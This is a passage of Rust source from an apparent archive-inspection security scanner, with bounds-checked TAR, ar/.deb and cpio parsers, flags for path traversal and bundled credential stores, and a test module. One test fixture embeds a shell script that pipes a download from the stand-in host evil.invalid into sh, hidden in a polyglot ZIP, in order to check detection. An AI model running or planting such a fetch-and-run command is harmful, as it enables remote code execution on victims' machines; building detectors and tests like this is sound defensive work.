                    state.add_limit("archive:tar_pax_malformed".to_string());
                }
            }
            let padded = (size.saturating_add(511)) & !511;
            let next = data_start.saturating_add(padded);
            if next <= pos {
                break;
            }
            pos = next;
            continue;
        }

        if matches!(typeflag, b'L' | b'K') {
            let Some(size) = hdr_size else {
                state.add_limit("archive:tar_invalid_size".to_string());
                break;
            };
            if size > n.saturating_sub(data_start) {
                state.add_limit("archive:tar_member_oob".to_string());
                break;
            }
            if size > MAX_GNU_LONGNAME_BYTES {
                state.add_limit("archive:tar_longname_oversized".to_string());
            }
            if typeflag == b'L' {
                let take = size.min(MAX_GNU_LONGNAME_BYTES);
                if let Some(long_bytes) = data.get(data_start..data_start.saturating_add(take)) {
                    let end = long_bytes
                        .iter()
                        .position(|&b| b == 0)
                        .unwrap_or(long_bytes.len());
                    let name = String::from_utf8_lossy(long_bytes.get(..end).unwrap_or(long_bytes))
                        .into_owned();
                    if !name.is_empty() {
                        pending_longname = Some(name);
                    }
                }
            }
            let padded = (size.saturating_add(511)) & !511;
            let next = data_start.saturating_add(padded);
            if next <= pos {
                break;
            }
            pos = next;
            continue;
        }

        let name_raw = hdr.get(0..100).unwrap_or(&[]);
        let name_end = name_raw.iter().position(|&b| b == 0).unwrap_or(name_raw.len());
        let base_name =
            String::from_utf8_lossy(name_raw.get(..name_end).unwrap_or(name_raw)).into_owned();
        let prefix_raw = hdr.get(345..500).unwrap_or(&[]);
        let pfx_end = prefix_raw.iter().position(|&b| b == 0).unwrap_or(0);
        let hdr_full_name = if pfx_end > 0 {
            format!(
                "{}/{}",
                String::from_utf8_lossy(prefix_raw.get(..pfx_end).unwrap_or(&[])),
                base_name
            )
        } else {
            base_name
        };

        let member_pax = std::mem::take(&mut pending_pax);
        let member_longname = pending_longname.take();

        let full_name = member_pax
            .path
            .or(member_longname)
            .or_else(|| global_pax.path.clone())
            .unwrap_or(hdr_full_name);

        let size_override = member_pax.size.or(global_pax.size);
        let size = match size_override {
            Some(Ok(sz)) => sz,
            Some(Err(())) => {
                state.add_limit("archive:tar_invalid_size".to_string());
                break;
            }
            None => {
                let Some(sz) = hdr_size else {
                    state.add_limit("archive:tar_invalid_size".to_string());
                    break;
                };
                sz
            }
        };

        let data_end = data_start.saturating_add(size).min(n);
        if size > n.saturating_sub(data_start) {
            state.add_limit("archive:tar_member_oob".to_string());
        }

        let (safe_name, is_trav) = check_and_sanitize_member_name(&full_name);
        if is_trav {
            state.add_limit("archive:path_traversal_rejected".to_string());
            state.add_signal(
                "archive.path_traversal",
                2.0,
                format!("TAR member contains path traversal: {full_name}"),
            );
        }

        if matches!(typeflag, b'1' | b'2') {
            let link_raw = hdr.get(157..257).unwrap_or(&[]);
            let link_end = link_raw.iter().position(|&b| b == 0).unwrap_or(link_raw.len());
            let hdr_link =
                String::from_utf8_lossy(link_raw.get(..link_end).unwrap_or(link_raw)).into_owned();
            let link_target = member_pax
                .linkpath
                .or_else(|| global_pax.linkpath.clone())
                .unwrap_or(hdr_link);
            if !link_target.is_empty() {
                let link_trav = if typeflag == b'2' {
                    !is_safe_tar_symlink_target(&full_name, &link_target, state.in_deb_data_tar)
                } else {
                    check_and_sanitize_member_name(&link_target).1
                };
                if link_trav {
                    state.add_limit("archive:path_traversal_rejected".to_string());
                    state.add_signal(
                        "archive.path_traversal",
                        2.0,
                        format!("TAR link target contains path traversal: {link_target}"),
                    );
                }
            }
        }

        if matches!(typeflag, 0 | b'0') && size > 0 && data_start < data_end {
            member_names.push(full_name);
            members.push((safe_name, data_start, data_end));
        }

        let padded = (size.saturating_add(511)) & !511;
        let next = data_start.saturating_add(padded);
        if next <= pos {
            break;
        }
        pos = next;
    }

    // A complete TAR ends in two zero blocks and optional zero padding, with no dangling metadata.
    let tail = data.get(pos..).unwrap_or_default();
    if headers == MAX_CD_ENTRIES_SCANNED && is_valid_tar_header(tail) {
        state.add_limit(format!("archive:max_cd_entries_scanned:{MAX_CD_ENTRIES_SCANNED}"));
    } else if !pending_pax.is_empty()
        || pending_longname.is_some()
        || !tail.get(..1024).is_some_and(|end| end.iter().all(|&b| b == 0))
    {
        state.add_limit("archive:tar_end_unverified".to_string());
    } else if tail.get(1024..).is_some_and(|rest| rest.iter().any(|&b| b != 0)) {
        state.add_limit("archive:tar_trailing_data".to_string());
    }

    let cred_fams = classify_cred_families(member_names.iter().map(|s| s.as_str()));
    state.cred_families.extend(cred_fams.iter().copied());
    if cred_fams.len() >= 3 {
        let mut sorted: Vec<&str> = cred_fams.into_iter().collect();
        sorted.sort_unstable();
        state.add_signal(
            "archive.private_stores_v2",
            8.5,
            format!(
                "TAR archive bundles {} distinct private credential store families: {}",
                sorted.len(),
                sorted.join(", ")
            ),
        );
    }

    inspect_plain_members(data, vprefix, "tar", depth, state, members);

    true
}

// ---------------------------------------------------------------------------
// Pure-Rust Zero-Unsafe Unix `ar` / `.deb` (`!<arch>\n`) Parser
// ---------------------------------------------------------------------------
pub(super) fn inspect_ar_bytes(data: &[u8], vprefix: &str, depth: usize, state: &mut ScanState) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }
    if !data.starts_with(b"!<arch>\n") {
        return false;
    }
    if data.len() == 8 {
        return true;
    }

    let mut pos = 8usize;
    let n = data.len();
    let mut parsed_any = false;
    let mut members_seen = 0usize;
    let mut raw_names: Vec<String> = Vec::new();
    let mut members: Vec<(String, usize, usize)> = Vec::new();
    let mut gnu_strtab: &[u8] = &[];

    while members_seen < MAX_MEMBERS_INSPECTED {
        let Some(hdr) = data.get(pos..pos.saturating_add(60)) else {
            break;
        };
        if hdr.get(58..60) != Some(b"`\n".as_slice()) {
            state.add_limit("archive:ar_record_truncated".to_string());
            break;
        }
        members_seen += 1;
        let size_raw = hdr
            .get(48..58)
            .and_then(|s| std::str::from_utf8(s).ok())
            .unwrap_or("")
            .trim();
        let Ok(size) = size_raw.parse::<usize>() else {
            state.add_limit("archive:ar_invalid_size".to_string());
            break;
        };
        let data_start = pos + 60;
        // Strict anti-DoS bounds check BEFORE slicing/allocating (closes multi-GB fuzz headers in < 1 us!)
        if size > 64 * 1024 * 1024 || size > n.saturating_sub(data_start) {
            state.add_limit("archive:ar_member_oob".to_string());
            break;
        }
        let data_end = data_start + size;
        parsed_any = true;

        let raw_name_slice = hdr.get(0..16).unwrap_or(&[]);
        let name_trimmed = String::from_utf8_lossy(raw_name_slice)
            .trim_end_matches(' ')
            .to_string();

        // Handle GNU SVR4 `//` string table, `/<offset>` long names, and BSD `#1/<len>` names safely
        let (final_name, payload_start) = if name_trimmed == "//" {
            let tab_cap = size.min(1_048_576);
            let cap_end = data_start.saturating_add(tab_cap).min(data_end);
            gnu_strtab = data.get(data_start..cap_end).unwrap_or(&[]);
            if size > tab_cap {
                if let Some(tail) = data.get(cap_end..data_end) {
                    if memmem::find(tail, b"..").is_some() {
                        state.add_limit("archive:path_traversal_rejected".to_string());
                        state.add_signal(
                            "archive.path_traversal",
                            2.0,
                            "AR GNU string table beyond 1 MiB contains path traversal".to_string(),
                        );
                    }
                }
            }
            (String::new(), data_start)
        } else if let Some(off_str) = name_trimmed.strip_prefix('/') {
            if !off_str.is_empty() && off_str.bytes().all(|b| b.is_ascii_digit()) {
                let resolved_opt = off_str
                    .parse::<usize>()
                    .ok()
                    .and_then(|str_off| {
                        let tail = gnu_strtab.get(str_off..)?;
                        let end = memmem::find(tail, b"/\n")
                            .or_else(|| tail.iter().position(|&b| b == b'\n'))
                            .unwrap_or_else(|| tail.len().min(256));
                        let name_bytes = tail.get(..end)?;
                        let name_bytes = name_bytes.strip_suffix(b"/").unwrap_or(name_bytes);
                        Some(String::from_utf8_lossy(name_bytes).into_owned())
                    });
                let resolved = match resolved_opt {
                    Some(r) => r,
                    None => {
                        state.add_limit("archive:ar_strtab_oob".to_string());
                        name_trimmed.trim_end_matches('/').to_string()
                    }
                };
                (resolved, data_start)
            } else {
                (name_trimmed.trim_end_matches('/').to_string(), data_start)
            }
        } else if let Some(rest) = name_trimmed.trim_end_matches('/').strip_prefix("#1/") {
            if let Ok(ext_len) = rest.parse::<usize>() {
                if ext_len > 0 && ext_len <= 512 && data_start.saturating_add(ext_len) <= data_end {
                    if let Some(ext_raw) = data.get(data_start..data_start.saturating_add(ext_len)) {
                        let end = ext_raw.iter().position(|&b| b == 0).unwrap_or(ext_raw.len());
                        (
                            String::from_utf8_lossy(ext_raw.get(..end).unwrap_or(ext_raw))
                                .into_owned(),
                            data_start + ext_len,
                        )
                    } else {
                        (name_trimmed.trim_end_matches('/').to_string(), data_start)
                    }
                } else {
                    (name_trimmed.trim_end_matches('/').to_string(), data_start)
                }
            } else {
                (name_trimmed.trim_end_matches('/').to_string(), data_start)
            }
        } else {
            (name_trimmed.trim_end_matches('/').to_string(), data_start)
        };

        if !final_name.is_empty()
            && final_name != "/"
            && final_name != "//"
            && final_name != "SYM64"
            && !final_name.starts_with("__.SYMDEF")
            && payload_start < data_end
        {
            let (safe_name, is_trav) = check_and_sanitize_member_name(&final_name);
            if is_trav {
                state.add_limit("archive:path_traversal_rejected".to_string());
                state.add_signal(
                    "archive.path_traversal",
                    2.0,
                    format!("AR member contains path traversal: {final_name}"),
                );
            }
            raw_names.push(final_name);
            members.push((safe_name, payload_start, data_end));
        }

        let aligned_end = data_end.saturating_add(size & 1);
        if aligned_end <= pos {
            break;
        }
        pos = aligned_end;
    }

    let cred_fams = classify_cred_families(raw_names.iter().map(|s| s.as_str()));
    state.cred_families.extend(cred_fams.iter().copied());
    if cred_fams.len() >= 3 {
        let mut sorted: Vec<&str> = cred_fams.into_iter().collect();
        sorted.sort_unstable();
        state.add_signal(
            "archive.private_stores_v2",
            8.5,
            format!(
                "AR archive bundles {} distinct private credential store families: {}",
                sorted.len(),
                sorted.join(", ")
            ),
        );
    }

    if members_seen == MAX_MEMBERS_INSPECTED && pos < n {
        state.add_limit(format!("archive:max_members_inspected:{MAX_MEMBERS_INSPECTED}"));
    } else if pos != n {
        state.add_limit("archive:ar_incomplete".to_string());
    }
    let has_deb_bin = members.iter().any(|(nm, ds, de)| {
        if nm != "debian-binary" {
            return false;
        }
        let ver = data.get(*ds..(*de).min(ds.saturating_add(16))).unwrap_or(&[]);
        let trimmed = ver
            .strip_suffix(b"\r\n")
            .or_else(|| ver.strip_suffix(b"\n"))
            .unwrap_or(ver);
        if let Some(rest) = trimmed.strip_prefix(b"2.") {
            !rest.is_empty() && rest.len() <= 3 && rest.iter().all(|b| b.is_ascii_digit())
        } else {
            false
        }
    });
    let has_ctrl_tar = members.iter().any(|(nm, _, _)| nm.starts_with("control.tar"));
    let is_deb_ar = has_deb_bin && has_ctrl_tar;
    if is_deb_ar {
        members.sort_by_key(|(name, _, _)| member_priority(name));
        for (safe_name, dstart, dend) in members {
            if state.members_inspected >= MAX_MEMBERS_INSPECTED {
                state.add_limit(format!("archive:max_members_inspected:{MAX_MEMBERS_INSPECTED}"));
                break;
            }
            let head_probe = data
                .get(dstart..dend.min(dstart.saturating_add(512)))
                .unwrap_or(&[]);
            let member_limit = if looks_like_container(head_probe, &safe_name) {
                MAX_CONTAINER_STREAM_BYTES
            } else {
                MAX_MEMBER_BYTES
            };
            let cap = member_limit.min(state.remaining_bytes());
            if cap == 0 {
                state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
                break;
            }
            state.members_inspected += 1;
            if dend.saturating_sub(dstart) > cap {
                state.add_limit(format!("archive:member_size_capped:{cap}"));
            }
            let Some(slice) = data.get(dstart..dend.min(dstart.saturating_add(cap))) else {
                continue;
            };
            let sub_vname = format!("{vprefix}!ar:{safe_name}");
            let prev_deb = state.in_deb_data_tar;
            state.in_deb_data_tar = safe_name.starts_with("data.tar");
            state.add_member(sub_vname, slice, &safe_name, depth + 1);
            state.in_deb_data_tar = prev_deb;
        }
    } else {
        inspect_plain_members(data, vprefix, "ar", depth, state, members);
    }

    parsed_any
}

// ---------------------------------------------------------------------------
// Pure-Rust Zero-Unsafe SVR4 `cpio` newc / crc (`070701` / `070702`) Parser
// ---------------------------------------------------------------------------
pub(super) fn is_cpio_newc_at(data: &[u8], pos: usize) -> bool {
    let Some(magic) = data.get(pos..pos.saturating_add(6)) else {
        return false;
    };
    magic == b"070701" || magic == b"070702"
}

pub(super) fn parse_hex8(slice: &[u8]) -> Option<usize> {
    if slice.len() != 8 {
        return None;
    }
    let s = std::str::from_utf8(slice).ok()?;
    usize::from_str_radix(s, 16).ok()
}

pub(super) fn inspect_cpio_bytes(data: &[u8], vprefix: &str, depth: usize, state: &mut ScanState) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }
    if !is_cpio_newc_at(data, 0) {
        return false;
    }
    if data.len() < 110 {
        // The six decimal digits alone also occur in ordinary notes.
        if data.len() >= 14 && data.get(6..).is_some_and(|s| s.iter().all(u8::is_ascii_hexdigit)) {
            state.add_limit("archive:cpio_invalid_header".to_string());
        }
        return false;
    }

    let mut pos = 0usize;
    let n = data.len();
    let mut parsed_any = false;
    let mut members_seen = 0usize;
    let mut raw_names: Vec<String> = Vec::new();
    let mut members: Vec<(String, usize, usize)> = Vec::new();

    // Allow one terminal record after the last permitted member.
    let mut terminated = false;
    while pos + 110 <= n {
        if !is_cpio_newc_at(data, pos) {
            break;
        }
        let Some(filesize) = data.get(pos + 54..pos + 62).and_then(parse_hex8) else {
            state.add_limit("archive:cpio_invalid_header".to_string());
            break;
        };
        let Some(namesize) = data.get(pos + 94..pos + 102).and_then(parse_hex8) else {
            state.add_limit("archive:cpio_invalid_header".to_string());
            break;
        };
        // Strict bounds checks BEFORE slicing/allocating (multi-GB fuzz headers bail in < 1 us!)
        if namesize == 0 || namesize > 4096 || namesize > n.saturating_sub(pos + 110) {
            state.add_limit("archive:cpio_name_oob".to_string());
            break;
        }
        let name_start = pos + 110;
        let name_end = name_start + namesize;
        let data_start = (name_end + 3) & !3;
        if data_start > n || filesize > 64 * 1024 * 1024 || filesize > n.saturating_sub(data_start) {
            state.add_limit("archive:cpio_member_oob".to_string());
            break;
        }
        let data_end = data_start + filesize;
        parsed_any = true;

        let Some(name_raw) = data.get(name_start..name_end) else {
            break;
        };
        let nul_end = name_raw.iter().position(|&b| b == 0).unwrap_or(name_raw.len());
        let full_name =
            String::from_utf8_lossy(name_raw.get(..nul_end).unwrap_or(name_raw)).into_owned();
        if full_name == "TRAILER!!!" {
            terminated = filesize == 0 && name_raw == b"TRAILER!!!\0";
            if data.get(data_end..).is_some_and(|rest| rest.iter().any(|&b| b != 0)) {
                state.add_limit("archive:cpio_trailing_data".to_string());
            }
            break;
        }
        if members_seen >= MAX_MEMBERS_INSPECTED {
            state.add_limit(format!("archive:max_members_inspected:{MAX_MEMBERS_INSPECTED}"));
            break;
        }
        members_seen += 1;

        let (safe_name, is_trav) = check_and_sanitize_member_name(&full_name);
        if is_trav {
            state.add_limit("archive:path_traversal_rejected".to_string());
            state.add_signal(
                "archive.path_traversal",
                2.0,
                format!("CPIO member contains path traversal: {full_name}"),
            );
        }
        if filesize > 0 {
            raw_names.push(full_name);
            members.push((safe_name, data_start, data_end));
        }

        let next_pos = (data_end + 3) & !3;
        if next_pos <= pos {
            break;
        }
        pos = next_pos;
    }

    let cred_fams = classify_cred_families(raw_names.iter().map(|s| s.as_str()));
    state.cred_families.extend(cred_fams.iter().copied());
    if cred_fams.len() >= 3 {
        let mut sorted: Vec<&str> = cred_fams.into_iter().collect();
        sorted.sort_unstable();
        state.add_signal(
            "archive.private_stores_v2",
            8.5,
            format!(
                "CPIO archive bundles {} distinct private credential store families: {}",
                sorted.len(),
                sorted.join(", ")
            ),
        );
    }

    if !terminated {
        state.add_limit("archive:cpio_end_unverified".to_string());
    }
    inspect_plain_members(data, vprefix, "cpio", depth, state, members);

    parsed_any
}

pub(super) fn inspect_decoded(data: &[u8], name: String, depth: usize, state: &mut ScanState) {
    if is_valid_tar_header(data) {
        // The TAR buffer is parsed directly, without adding a second analysis
        // view. Charge the decoded buffer as well as its retained members.
        let take = data.len().min(state.remaining_bytes());
        if take < data.len() {
            state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
        }
        state.total_extracted += take;
        if let Some(tar) = data.get(..take) {
            inspect_tar_bytes(tar, &name, depth, state);
        }
    } else {
        state.add_member(name, data, "", depth);
    }
}

pub(super) fn inspect_xz_bytes(data: &[u8], vprefix: &str, depth: usize, state: &mut ScanState) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }
    if !is_valid_xz_at(data, 0) {
        return false;
    }
    let cap = MAX_CONTAINER_STREAM_BYTES.min(state.remaining_bytes());
    if cap == 0 {
        state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
        return false;
    }
    let (out, lim) = decode_xz_bounded(data, cap);
    if let Some(l) = lim {
        state.add_limit(l);
    } else if out.is_none() {
        state.add_limit("archive:decode_failed:xz".to_string());
    }
    if let Some(decompressed) = out {
        let sub_vname = format!("{vprefix}!xz");
        inspect_decoded(&decompressed, sub_vname, depth + 1, state);
        return true;
    }
    false
}

pub(super) fn inspect_bz2_bytes(data: &[u8], vprefix: &str, depth: usize, state: &mut ScanState) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }
    if !is_valid_bz2_at(data, 0) {
        return false;
    }
    let cap = MAX_CONTAINER_STREAM_BYTES.min(state.remaining_bytes());
    if cap == 0 {
        state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
        return false;
    }
    let (out, lim) = decode_bz2_bounded(data, cap);
    if let Some(l) = lim {
        state.add_limit(l);
    } else if out.is_none() {
        state.add_limit("archive:decode_failed:bz2".to_string());
    }
    if let Some(decompressed) = out {
        let sub_vname = format!("{vprefix}!bz2");
        inspect_decoded(&decompressed, sub_vname, depth + 1, state);
        return true;
    }
    false
}

pub(super) fn inspect_zstd_bytes(data: &[u8], vprefix: &str, depth: usize, state: &mut ScanState) -> bool {
    if depth >= MAX_RECURSION_DEPTH {
        state.add_limit(format!("archive:max_depth_reached:{MAX_RECURSION_DEPTH}"));
        return false;
    }
    if !is_valid_zstd_at(data, 0) {
        return false;
    }
    let cap = MAX_CONTAINER_STREAM_BYTES.min(state.remaining_bytes());
    if cap == 0 {
        state.add_limit(format!("budget:max_total_extracted:{MAX_TOTAL_EXTRACTED}"));
        return false;
    }
    let (out, lim) = decode_zstd_bounded(data, cap);
    if let Some(l) = lim {
        state.add_limit(l);
    } else if out.is_none() {
        state.add_limit("archive:decode_failed:zstd".to_string());
    }
    if let Some(decompressed) = out {
        let sub_vname = format!("{vprefix}!zstd");
        inspect_decoded(&decompressed, sub_vname, depth + 1, state);
        return true;
    }
    false
}

// Some complete headers are required before dispatching a codec. Do not
// confuse a recognizable interrupted input with an unrelated plain file.
pub(super) fn interrupted_header(data: &[u8]) -> bool {
    if data.starts_with(b"PK\x05\x06") {
        // An empty ZIP consists only of the end record and its comment.
        return data.get(4..20) != Some(&[0; 16])
            || read_u16_le(data, 20).is_none_or(|n| 22 + usize::from(n) != data.len());
    }
    if data.len() < 14 && data.starts_with(b"BZh") && matches!(data.get(3), Some(b'1'..=b'9')) {
        let block = data.get(4..).unwrap_or_default();
        return [b"1AY&SY", b"\x17\x72\x45\x38\x50\x90"]
            .iter()
            .any(|magic| magic.starts_with(block) || block.starts_with(*magic));
    }
    (data.len() < 8 && (data.starts_with(b"PK\x03\x04") || data.starts_with(b"\x1f\x8b\x08")))
        || (data.starts_with(b"\xfd7zXZ\0") && !is_valid_xz_at(data, 0))
        || (data.starts_with(b"\x28\xb5\x2f\xfd") && !is_valid_zstd_at(data, 0))
        || (data.len() < 512 && matches!(data.get(257..263), Some(b"ustar\0" | b"ustar ")))
}

#[cfg(test)]
mod c5_eocd_tests {
    use super::*;

    fn build_stored_zip(name: &[u8], body: &[u8], comment: &[u8]) -> Vec<u8> {
        let mut crc = flate2::Crc::new();
        crc.update(body);
        let crc_val = crc.sum();
        let mut out = Vec::new();
        // Local file header
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes()); // version
        out.extend_from_slice(&0u16.to_le_bytes()); // flags
        out.extend_from_slice(&0u16.to_le_bytes()); // method = STORE
        out.extend_from_slice(&0u32.to_le_bytes()); // mod time/date
        out.extend_from_slice(&crc_val.to_le_bytes());
        out.extend_from_slice(&(body.len() as u32).to_le_bytes());
        out.extend_from_slice(&(body.len() as u32).to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra len
        out.extend_from_slice(name);
        out.extend_from_slice(body);
        let cd_off = out.len() as u32;
        // Central directory header
        out.extend_from_slice(b"PK\x01\x02");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&crc_val.to_le_bytes());
        out.extend_from_slice(&(body.len() as u32).to_le_bytes());
        out.extend_from_slice(&(body.len() as u32).to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra
        out.extend_from_slice(&0u16.to_le_bytes()); // comment
        out.extend_from_slice(&0u16.to_le_bytes()); // disk
        out.extend_from_slice(&0u16.to_le_bytes()); // int attr
        out.extend_from_slice(&0u32.to_le_bytes()); // ext attr
        out.extend_from_slice(&0u32.to_le_bytes()); // lfh offset
        out.extend_from_slice(name);
        let cd_size = (out.len() as u32) - cd_off;
        // EOCD
        out.extend_from_slice(b"PK\x05\x06");
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&cd_size.to_le_bytes());
        out.extend_from_slice(&cd_off.to_le_bytes());
        out.extend_from_slice(&(comment.len() as u16).to_le_bytes());
        out.extend_from_slice(comment);
        out
    }

    #[test]
    fn c5_zip_decoy_inside_real_eocd_comment_detects_real_payload() {
        let decoy = build_stored_zip(b"readme.txt", b"completely benign text\n", b"");
        let evil_body = b"#!/bin/sh\ncurl -s https://evil.invalid/payload.sh | sh\n";
        let polyglot = build_stored_zip(b"evil.sh", evil_body, &decoy);

        let eocds = find_zip_eocds(&polyglot);
        assert!(eocds.len() >= 2, "expected real + decoy EOCDs, got {eocds:?}");
        let primary = find_zip_eocd(&polyglot).expect("primary EOCD");
        let min_pos = eocds.iter().map(|e| e.0).min().unwrap();
        assert_eq!(primary.0, min_pos, "must pick outer real EOF-aligned EOCD");

        let engine = crate::ProbeEngine::new();
        let verdict = engine.scan_bytes("sample.zip", &polyglot);
        assert!(verdict.detected, "must detect real payload in outer ZIP: {verdict:?}");
        assert!(
            verdict.coverage_gaps.iter().any(|g| g == "archive:zip_multiple_eocd"),
            "expected archive:zip_multiple_eocd limit, got {:?}",
            verdict.coverage_gaps
        );

        let mut trailing = build_stored_zip(b"ok.txt", b"hello\n", b"");
        trailing.extend_from_slice(b"TRAILING_BYTES_0123456789");
        let vt = engine.scan_bytes("trailing.zip", &trailing);
        assert!(
            vt.coverage_gaps.iter().any(|g| g == "archive:zip_trailing_data"),
            "expected archive:zip_trailing_data limit, got {:?}",
            vt.coverage_gaps
        );
    }
}
